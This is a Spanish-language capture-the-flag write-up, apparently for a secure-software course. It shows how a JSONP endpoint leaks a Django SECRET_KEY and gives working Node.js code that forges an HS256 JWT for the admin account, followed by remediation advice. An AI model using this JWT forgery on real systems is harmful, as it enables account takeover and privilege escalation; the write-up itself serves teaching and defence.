# Challenge — Consulta de multas (Exposición de SECRET_KEY → forja de JWT → escalamiento a administrador)

## Consigna

**Ignacio** no quiere pagar las multas que le hicieron porque las considera injustas. Hay que **volverse administrador** de la aplicación para, desde ahí, "pagar" las multas que Ignacio debe.

Datos que entrega el enunciado:

- Usuario de Ignacio: `ignacio_123@yopmail.com` — clave `12345678`.
- **Pista:** el email del administrador es `administrador_multas@yopmail.com`.

---

## Lo que me dieron

- Sitio: `https://chl-<uuid>-consulta-multas.softwareseguro.com.ar/` (`challenge-id=15`).
- La cuenta común de Ignacio y una pista con el **email del admin** (ambas `@yopmail.com`).
- Un dashboard con las multas impagas de Ignacio, una sección de multas pagadas y un formulario de "Enviar reclamo/comentario".

Logueado como Ignacio (login por `POST /login/` con cuerpo **form-urlencoded** `usuario=...&clave=...`), mapeé los endpoints:

| Método | Ruta | Uso |
|--------|------|-----|
| POST | `/login/` | `usuario` + `clave`. No devuelve body: la sesión viaja por **cookie** |
| GET | `/multas` | Multas impagas del usuario |
| GET | `/multas_pagadas/` | Multas ya pagadas |
| GET | `/perfil/` | Dashboard (HTML) |
| POST | `/enviar_comentario/` | `comentario=...` → `{"mensaje":"OK"}` |
| GET | `/jsonp/?callback=procesarDatos` | **Devuelve la configuración de Django (vulnerable)** |

---

## La sesión: un JWT que decide el rol por el email

La autenticación es una cookie **`auth`** (con flag `HttpOnly`, así que `document.cookie` devuelve `""`). Su valor es un **JWT HS256**. Decodificando el payload del token de Ignacio:

```json
// header
{ "typ": "JWT", "alg": "HS256" }
// payload
{
  "user_id": 1,
  "username": "ignacio_123@yopmail.com",
  "exp": 1798407489,
  "email": "ignacio_123@yopmail.com",
  "orig_iat": 1797802689
}
```

Dos observaciones clave:

1. El claim `orig_iat` delata que es un JWT de **django-rest-framework-jwt**. En esa librería, la firma usa por defecto el **`SECRET_KEY`** de Django, y el usuario se resuelve **por el `username` del payload**.
2. **No hay un campo de rol.** El backend decide quién es administrador **por el usuario/email del token**. Y el enunciado nos regaló el email del admin. Conclusión: si logramos **firmar un JWT válido con `username`/`email` = `administrador_multas@yopmail.com`**, la app nos trata como admin.

El problema es la firma: HS256 va firmado con un secreto que no tenemos. Crackearlo por fuerza bruta no sirve (un `SECRET_KEY` de Django son 50 caracteres aleatorios). Necesitamos **el secreto en sí**.

---

## La vulnerabilidad: `/jsonp/` filtra la configuración de Django

Apenas se entra al dashboard, se dispara una llamada **JSONP**:

```
GET /jsonp/?callback=procesarDatos
```

cuya respuesta expone la configuración del servidor **en texto plano**, incluido el secreto de firma:

```js
procesarDatos({
  "MODO_DESARROLLO": false,
  "LANGUAGE_CODE": "en-us",
  "TIME_ZONE": "UTC",
  "USE_I18N": true,
  "USE_L10N": true,
  "USE_TZ": true,
  "SECRET_KEY": "123456@pz*+2p(e10(n7891"    // <-- el secreto de firma del JWT
})
```

Esto es una **Exposición de Información Sensible** (OWASP: *Sensitive Data Exposure* / *Security Misconfiguration*): un endpoint público escupe el `SECRET_KEY`, que en Django firma sesiones, tokens de reset, CSRF y, acá, los JWT. Con el secreto en la mano, el esquema de firma deja de proteger nada.

---

## Explotación

### 1. Verificar que la `SECRET_KEY` es la correcta

Antes de forjar nada, confirmo el secreto **re-firmando el token original de Ignacio** y comparando contra su firma real. Si coinciden, la clave es la de producción. (Script en Node, offline, sin tocar el servidor.)

```js
const crypto = require('crypto');
const SECRET = "123456@pz*+2p(e10(n7891";
const headerB64  = "eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9";
const payloadB64 = "eyJ1c2VyX2lkIjoxLCJ1c2VybmFtZSI6ImlnbmFjaW9fMTIzQHlvcG1haWwuY29tIiwiZXhwIjoxNzk4NDA3NDg5LCJlbWFpbCI6ImlnbmFjaW9fMTIzQHlvcG1haWwuY29tIiwib3JpZ19pYXQiOjE3OTc4MDI2ODl9";
const firmaReal  = "wwaZBjjrkVmOjRdq2nrwszxF4jbvTZ43WxrgFUp04Ew";

const reSig = crypto.createHmac('sha256', SECRET)
  .update(headerB64 + '.' + payloadB64)
  .digest('base64').replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'');

console.log(reSig === firmaReal ? "SECRET_KEY correcta ✅" : "no coincide");
// -> SECRET_KEY correcta ✅   (firma recalculada == firma original, exacta)
```

### 2. Forjar un JWT firmado como el administrador

Mismo header y claims, pero con el `username` y el `email` del admin:

```js
function b64url(x){return Buffer.from(x).toString('base64').replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'');}

const header  = { typ:"JWT", alg:"HS256" };
const payload = {
  user_id: 1,
  username: "administrador_multas@yopmail.com",   // <-- DRF-JWT resuelve el user por aquí
  exp: 1798407489,
  email: "administrador_multas@yopmail.com",
  orig_iat: 1797802689
};

const data = b64url(JSON.stringify(header)) + '.' + b64url(JSON.stringify(payload));
const sig  = crypto.createHmac('sha256', SECRET).update(data)
  .digest('base64').replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'');

console.log(data + '.' + sig);
// -> eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.<payload-admin>.H9IbfZpF7_QX88mEinpVGfBbIF8DkrZlnkPxmAOF0MA
```

### 3. Inyectar el token y recargar

Como la cookie es `HttpOnly`, no se puede setear por JS, pero sí **editarla a mano** en DevTools: **Almacenamiento → Cookies → (dominio) → `auth`**, doble clic en el valor, pegar el token forjado, Enter, y recargar.

### Resultado

Al recargar, la app valida la firma (correcta, porque usamos su propia `SECRET_KEY`), resuelve el usuario `administrador_multas@yopmail.com` y carga el **perfil de administrador**:

> **SOS ADMINISTRADOR.**
> **SUPERASTE EL DESAFÍO. CÓDIGO: `e470ca488c867e223fb`**

- **Rol escalado de usuario común a administrador** sin conocer la contraseña del admin.
- Desafío superado ✅

> Nota: la instancia rotó de subdominio durante las pruebas y el token forjado **siguió funcionando**. Eso confirma que la `SECRET_KEY` está fija en la imagen del challenge (idéntica para todas las instancias), lo que en un sistema real multiplicaría el impacto: un solo secreto filtrado compromete todos los despliegues.

---

## Lo que deja el ejercicio

La cadena fue: **un endpoint filtra el `SECRET_KEY`** → con ese secreto **firmo un JWT válido** → como el rol se deduce del **usuario del token** y no de un control server-side, **me convierto en administrador**. Cada eslabón es un error clásico:

- **No exponer nunca la configuración ni secretos.** El `/jsonp/?callback=...` no tendría que existir en producción, y mucho menos devolver `SECRET_KEY`. Los secretos van en variables de entorno / un gestor de secretos, jamás en una respuesta HTTP. Si un secreto se filtró, hay que **rotarlo** (y con él se invalidan todos los tokens).
- **El `SECRET_KEY` es la llave maestra de Django.** Firma sesiones, JWT, tokens de reset de contraseña, CSRF y firmas varias. Filtrarlo equivale a entregar la aplicación entera. Debe ser largo, aleatorio y **distinto por entorno** (no hardcodeado en la imagen).
- **La autorización no puede depender de un claim que el cliente controla.** Que seas admin no puede deducirse del `username`/`email` del token sin más: hay que validar el rol contra la base en cada request, y usar tokens de vida corta. Idealmente, firma **asimétrica (RS256/EdDSA)** para que el servidor firme con la privada y los clientes solo verifiquen con la pública: así, filtrar la clave de verificación no permite forjar tokens.
- **Defensa en profundidad:** el `JSONP` encima habilita lectura cross-origin de esos datos (CORS por diseño del patrón JSONP). Sumado a la fuga, cualquier sitio podía leer el secreto.

Es la continuación natural de lo que venimos viendo en el módulo: **no confiar en lo que viene del cliente para decidir identidad o autorización.** Acá el servidor confió en el usuario que declaraba el token, y encima nos regaló la llave para firmarlo.
